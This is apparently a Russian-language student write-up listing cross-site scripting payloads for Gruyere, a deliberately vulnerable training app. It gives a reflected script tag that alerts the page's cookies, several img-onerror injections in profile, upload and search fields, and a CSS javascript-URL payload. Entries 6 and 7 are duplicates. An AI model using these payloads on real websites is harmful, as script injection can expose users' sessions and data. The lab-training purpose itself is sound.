# Payloads для gruyere

_Пример оформления работы_

## Payload 1

При переходе по ссылке `https://example.com/example`. Параметр `example` можно заменить на пейлоад `<script>alert(document.cookies)</script>` для выполнения Reflected XSS инъекции в элементе `<div id="search-query-param">...</div>`, который покажет куки файлы пользователя

## Payload 2

При вводе скрипта `<img src/onerror=alert(8)>` на странице `editprofile.gtl` в форму редактирования 

## Payload 3

При изменении цвета на скрипт `<STYLE type="text/css">BODY{background:url("javascript:javascript:alert(1)")}</STYLE>` и вход на аккаунт

## Payload 4

При загрузке скрипта `<img src/onerror=alert(8)>` на страницу `editprofile.gtl` в форму редактирования Homepage

## Payload 5

При загрузке скрипта `<img src/onerror=alert(8)>` в html файле а после перехода на главную страницу

## Payload 6

При вводе скрипта `<img src/onerror=alert(8)>` в поисковую стороку на главной странице 

## Payload 7

При вводе скрипта `<img src/onerror=alert(8)>` в поисковую стороку на главной странице 
...
